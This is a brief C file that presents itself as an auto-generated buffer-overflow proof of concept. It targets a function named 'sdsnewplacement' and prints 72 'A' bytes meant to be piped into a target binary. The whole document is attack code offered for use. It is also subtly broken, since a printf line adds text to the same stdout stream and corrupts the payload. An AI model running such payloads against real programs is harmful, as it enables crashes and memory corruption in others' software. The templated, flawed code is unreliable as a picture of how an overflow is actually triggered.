/* Auto-generated PoC: buffer_overflow */
/* Target: 缓冲区溢出导致内存损坏 */
/* Vulnerable function: sdsnewplacement — run target binary with: ./target < payload.bin or use run_poc.py */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
int main(void) {
    size_t payload_len = 72;
    char *payload = (char*)malloc(payload_len + 1);
    if (!payload) return 1;
    memset(payload, 'A', payload_len);
    payload[payload_len] = '\0';
    printf("Payload length: %zu\n", payload_len);
    fwrite(payload, 1, payload_len, stdout);  /* pipe to target: ./target < payload.bin */
    free(payload);
    return 0;
}